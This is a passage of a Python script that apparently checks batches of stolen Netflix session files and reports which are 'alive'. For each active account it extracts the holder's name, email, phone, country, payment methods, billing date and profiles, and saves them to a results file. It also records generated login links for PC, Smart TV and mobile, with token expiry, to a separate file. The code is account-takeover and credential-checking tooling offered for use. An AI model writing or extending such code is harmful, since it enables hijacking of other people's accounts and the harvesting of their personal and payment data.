                # Active session
                alive_count += 1
                status_msg = res["status_msg"]
                data = res["data"]
                links = res["links"]
                expiry_str = res["expiry_str"]
                link_err = res["link_err"]

                box_rows: List[str] = [
                    format_kv_line("Status", f"ACTIVE — {status_msg}", inner_w, value_color=GREEN),
                    format_kv_line("Holder", data["name"], inner_w, value_color=WHITE),
                    format_kv_line("Email", data["email"], inner_w, value_color=WHITE),
                    format_kv_line("Phone", data["phone"], inner_w, value_color=WHITE),
                    format_kv_line("Country", data["country"], inner_w, value_color=WHITE),
                    format_kv_line("Membership", data["membership_status"], inner_w, value_color=GREEN),
                    format_kv_line("Plan", f"{data['plan_name']} ({data['quality']})", inner_w, value_color=YELLOW),
                    format_kv_line("Billing", data["billing_date"], inner_w, value_color=WHITE),
                ]
                if data["payment_methods"]:
                    box_rows.append(
                        format_kv_line("Payment", ", ".join(data["payment_methods"]), inner_w, value_color=WHITE)
                    )
                box_rows.append(
                    format_kv_line("Profiles", f"{len(data['profiles'])} detected", inner_w, value_color=WHITE)
                )

                # Save to results/alive.txt
                alive_entry = [
                    "=" * 65,
                    f"FILE:           {filename}",
                    f"CHECKED AT:     {timestamp}",
                    f"ACCOUNT HOLDER: {data['name']}",
                    f"EMAIL:          {data['email']}",
                    f"PHONE:          {data['phone']}",
                    f"COUNTRY:        {data['country']}",
                    f"STATUS:         {data['membership_status']}",
                    f"PLAN:           {data['plan_name']} ({data['quality']} - {data['max_streams']})",
                    f"NEXT BILLING:   {data['billing_date']}",
                    f"PAYMENT:        {', '.join(data['payment_methods']) if data['payment_methods'] else 'N/A'}",
                ]
                if data['extra_members_max'] > 0:
                    alive_entry.append(f"EXTRA MEMBERS:  {data['extra_members_used']} / {data['extra_members_max']}")
                    for slot_idx, slot in enumerate(data['extra_slots'], 1):
                        em = f" ({slot['email']})" if slot['email'] != 'N/A' else ''
                        alive_entry.append(f"  Slot {slot_idx}: {slot['name']}{em} [{slot['state']}]")

                if data['profiles']:
                    alive_entry.append(f"PROFILES ({len(data['profiles'])}):")
                    for p_idx, p in enumerate(data['profiles'], 1):
                        badges = []
                        if p["is_owner"]:
                            badges.append("Owner")
                        if p["is_kids"]:
                            badges.append("Kids")
                        if p["is_locked"]:
                            badges.append("Locked")
                        b_str = f" [{', '.join(badges)}]" if badges else ""
                        alive_entry.append(f"  {p_idx}. {p['name']}{b_str}")

                alive_entry.append("=" * 65 + "\n\n")
                append_to_file(ALIVE_FILE, "\n".join(alive_entry))

                # Step 3 results (single-line truncated in terminal UI; full in links.txt)
                box_rows.append("---")
                if links is not None:
                    box_rows.append(format_kv_line("Token Expiry", expiry_str, inner_w, value_color=YELLOW))
                    box_rows.append(format_kv_line("PC Link", links["PC / Browser"], inner_w, value_color=CYAN))
                    box_rows.append(format_kv_line("Smart TV", links["Smart TV"], inner_w, value_color=CYAN))
                    box_rows.append(format_kv_line("Mobile App", links["Mobile App"], inner_w, value_color=CYAN))

                    # Save full untruncated links to results/links.txt
                    links_entry = [
                        "=" * 65,
                        f"FILE:         {filename}",
                        f"EMAIL:        {data['email']} | PLAN: {data['plan_name']}",
                        f"TOKEN EXPIRY: {expiry_str}",
                        "-" * 65,
                        f"PC / Browser: {links['PC / Browser']}",
                        f"Smart TV:     {links['Smart TV']}",
                        f"Mobile App:   {links['Mobile App']}",
                        "=" * 65 + "\n\n",
                    ]
                    append_to_file(LINKS_FILE, "\n".join(links_entry))
                else:
                    box_rows.append(format_kv_line("Link Error", link_err or "Unknown error", inner_w, value_color=NETFLIX_RED))
                    append_to_file(
                        LINKS_FILE,
                        f"[{timestamp}] {filename} ({data['email']}) -> Link Generation Error: {link_err}\n\n"
                    )

                draw_box(
                    f"[{idx}/{total_files}] {filename} — ACTIVE",
                    box_rows,
                    border_color=GREEN,
                    title_color=BOLD + GREEN,
                )
                print()

    # Final Summary Box
    sum_w = get_box_width() - 4
    summary_rows = [
        format_kv_line("Total Scanned", str(total_files), sum_w, label_width=16, value_color=WHITE),
        format_kv_line("Active / Alive", str(alive_count), sum_w, label_width=16, value_color=GREEN),
        format_kv_line("Dead / Invalid", str(dead_count), sum_w, label_width=16, value_color=RED),
        "---",
        format_kv_line("Alive File", os.path.relpath(ALIVE_FILE, SCRIPT_DIR), sum_w, label_width=16, value_color=CYAN),
        format_kv_line("Dead File", os.path.relpath(DEAD_FILE, SCRIPT_DIR), sum_w, label_width=16, value_color=CYAN),
        format_kv_line("Links File", os.path.relpath(LINKS_FILE, SCRIPT_DIR), sum_w, label_width=16, value_color=CYAN),
    ]
    draw_box("BATCH SCAN SUMMARY", summary_rows, border_color=CYAN, title_color=BOLD + WHITE)
    print()


if __name__ == "__main__":
    main()